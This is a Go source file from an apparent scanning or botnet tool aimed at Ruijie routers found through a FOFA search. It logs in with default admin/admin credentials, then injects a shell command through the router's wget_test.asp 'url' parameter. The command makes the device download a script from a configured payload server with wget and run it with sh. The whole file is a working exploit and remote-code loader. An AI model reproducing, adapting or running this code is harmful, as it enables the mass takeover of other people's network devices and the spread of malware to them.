// fofa query: "锐捷网络" && server=="HTTPD_gw 1.0"
package router

import (
	"crypto/tls"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"scanner/config"
	"strings"
	"sync"
	"time"
)

func NewRujie(wg *sync.WaitGroup, target string) {
	defer wg.Done()
	fmt.Printf("[+] found rujie router: %s\n", target)

	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
	}

	client := &http.Client{
		Transport: tr,
		Timeout:   5 * time.Second,
	}

	parts := strings.Split(target, ":")
	var protocol string
	if len(parts) > 1 && strings.Contains(parts[1], "44") {
		protocol = "https"
	} else {
		protocol = "http"
	}

	fmt.Printf("[%s] Using protocol: %s\n", target, protocol)

	loginURL := fmt.Sprintf("%s://%s/login.cgi", protocol, target)
	loginData := url.Values{}
	loginData.Set("user", "admin")
	loginData.Set("password", "admin")

	req, err := http.NewRequest("POST", loginURL, strings.NewReader(loginData.Encode()))
	if err != nil {
		fmt.Printf("[%s] Failed to create login request: %v\n", target, err)
		return
	}

	req.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:140.0) Gecko/20100101 Firefox/140.0 Ponygirl/1.0")
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	req.Header.Set("Accept-Language", "en-US,en;q=0.5")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Upgrade-Insecure-Requests", "1")
	req.Header.Set("Priority", "u=0, i")
	req.Header.Set("Referer", "meow")

	resp, err := client.Do(req)
	if err != nil {
		fmt.Printf("[%s] Login request failed: %v\n", target, err)
		return
	}
	defer resp.Body.Close()

	cookies := resp.Header.Get("Set-Cookie")
	if cookies == "" || !strings.Contains(cookies, "gw_userid") {
		fmt.Printf("[%s] Login failed - no valid cookie\n", target)
		return
	}

	fmt.Printf("[%s] Successfully logged in\n", target)

	command := fmt.Sprintf("cd /tmp; rm -rf %s; wget http://%s/%s; busybox wget http://%s/%s; sh %s rujie;", config.Script, config.PayloadServer, config.Script, config.PayloadServer, config.Script, config.Script)
	execURL := fmt.Sprintf("%s://%s/wget_test.asp?url=$(%s)&count=1", protocol, target, url.QueryEscape(command))

	execReq, err := http.NewRequest("GET", execURL, nil)
	if err != nil {
		fmt.Printf("[%s] Failed to create payload request: %v\n", target, err)
		return
	}

	execReq.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:140.0) Gecko/20100101 Firefox/140.0 Ponygirl/1.0")
	execReq.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	execReq.Header.Set("Accept-Language", "en-US,en;q=0.5")
	execReq.Header.Set("Upgrade-Insecure-Requests", "1")
	execReq.Header.Set("Priority", "u=0, i")
	execReq.Header.Set("Pragma", "no-cache")
	execReq.Header.Set("Cache-Control", "no-cache")
	execReq.Header.Set("Cookie", cookies)

	execResp, err := client.Do(execReq)
	if err != nil {
		fmt.Printf("[%s] Payload request failed: %v\n", target, err)
		return
	}
	defer execResp.Body.Close()

	body, err := io.ReadAll(execResp.Body)
	if err != nil {
		fmt.Printf("[%s] Failed to read response body: %v\n", target, err)
		return
	}

	if strings.Contains(string(body), "ret:0") {
		fmt.Printf("[%s] Executed payload :3\n", target)
	} else {
		fmt.Printf("[%s] Payload execution failed\n", target)
	}
}
